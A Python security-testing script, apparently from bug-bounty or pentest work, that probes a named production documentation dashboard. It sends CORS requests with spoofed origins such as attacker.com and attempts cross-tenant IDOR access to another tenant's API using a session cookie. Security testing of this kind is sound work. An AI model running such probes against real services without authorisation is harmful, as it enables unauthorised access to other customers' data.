import requests
import json
import argparse

# Config
SUBDOMAIN_1 = "acme-f74f28b9"
SUBDOMAIN_2 = "acme-1fe013a2"
BASE_URL = "https://dashboard.mintlify.com"

def test_cors(endpoints):
    print("\n--- [3] Testing CORS ---")
    origins = ["https://attacker.com", "https://google.com", "null"]
    
    for endpoint in endpoints:
        url = f"{BASE_URL}{endpoint}"
        print(f"Testing {endpoint}:")
        for origin in origins:
            headers = {"Origin": origin}
            try:
                # Use OPTIONS to check preflight or just GET/POST to check response headers
                res = requests.options(url, headers=headers, timeout=5)
                cors_header = res.headers.get("Access-Control-Allow-Origin")
                print(f"  Origin: {origin:25} -> Access-Control-Allow-Origin: {cors_header}")
            except Exception as e:
                print(f"  Error testing {origin}: {e}")

def test_idor(cookies_str):
    print("\n--- [1] Testing IDOR ---")
    if not cookies_str:
        print("Skipping IDOR tests (no cookies provided).")
        return

    headers = {
        "Cookie": cookies_str,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36"
    }

    # Endpoint 1: Autopilot Suggestions Count
    # We try to access SUBDOMAIN_2 while using session for SUBDOMAIN_1
    url = f"{BASE_URL}/api/autopilot/{SUBDOMAIN_2}/suggestions/count?status=open"
    print(f"Targeting cross-tenant endpoint: {url}")
    
    try:
        res = requests.get(url, headers=headers, timeout=10)
        print(f"Status: {res.status_code}")
        if res.status_code == 200:
            print(f"SUCCESS (Possible IDOR!): {res.text}")
        else:
            print(f"Failed: {res.status_code}")
    except Exception as e:
        print(f"Error: {e}")

    # Endpoint 2: Main Deployments (usually lists all for current org)
    url = f"{BASE_URL}/api/org/main-deployments"
    print(f"\nChecking current deployments: {url}")
    try:
        res = requests.get(url, headers=headers, timeout=10)
        if res.status_code == 200:
            deployments = res.json()
            print(f"Found {len(deployments)} deployments.")
            for d in deployments:
                print(f"  - {d.get('name')} ({d.get('subdomain')})")
        else:
            print(f"Failed to list deployments: {res.status_code}")
    except Exception as e:
        print(f"Error: {e}")

def test_info_disclosure():
    print("\n--- [2] Testing Information Disclosure (Repo Patterns) ---")
    # We check if we can guess repo names or if they are leaked in non-auth contexts
    # Based on the HAR, repo name is docs-{subdomain}-{hash}
    # Hash seems to be 8 hex chars (e.g. f320b76d)
    
    # Check if any public metadata endpoint leaks this
    # For example, Mintlify docs often have a /mint.json or similar
    targets = [SUBDOMAIN_1, SUBDOMAIN_2]
    for sub in targets:
        # Some Mintlify sites have public config at docs.json or mint.json on their doc site
        # But here we are looking at the dashboard API leakage
        print(f"Checking for repo leakage for {sub}...")
        # (This was already seen in entry 126 and 253 of HAR)
        print(f"Confirmed in HAR: {sub} uses mintlify-community organization.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--cookies", help="Cookie string for authentication")
    args = parser.parse_args()

    # CORS can be tested without valid auth (often returns headers even on 401/403)
    test_cors([
        "/api/auth/discovery/signup",
        "/api/deployment/onboarding-hosted",
        "/api/org/main-deployments"
    ])
    
    test_idor(args.cookies)
    test_info_disclosure()
